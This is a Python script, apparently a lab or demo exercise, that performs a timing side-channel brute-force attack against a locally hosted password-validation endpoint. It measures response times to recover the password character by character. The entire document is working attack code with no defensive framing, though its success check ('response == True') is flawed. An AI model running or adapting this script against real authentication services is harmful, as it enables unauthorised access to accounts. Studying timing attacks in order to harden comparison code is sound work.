import time
import requests 
import random

URL = "http://127.0.0.1:5000/validate_password"

reference_time = []
for i in range(1,10):
    time_start = time.time()
    response = requests.post(URL, json={"user_input": ""})
    time_end = time.time()
    reference_time.append(time_end - time_start)

mean_reference_time = sum(reference_time) / len(reference_time)
print("Mean reference time: ", mean_reference_time)


validated_char_number = 0
brutforce_password = ""
while True:
    brutforce_password = "".join(list(brutforce_password)[:validated_char_number]) + random.choice('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()') + "".join(list(brutforce_password)[validated_char_number+1:])

    time_start = time.time()
    response = requests.post(URL, json={"user_input": brutforce_password})
    time_end = time.time()
    run_time = time_end - time_start
    print("Run time: ", run_time)
    validated_char_number = int(run_time / mean_reference_time)
    if response == True:
        print("Password found: ", brutforce_password)
        break   
    else:
        print("Found so far: ", list(brutforce_password)[:validated_char_number])
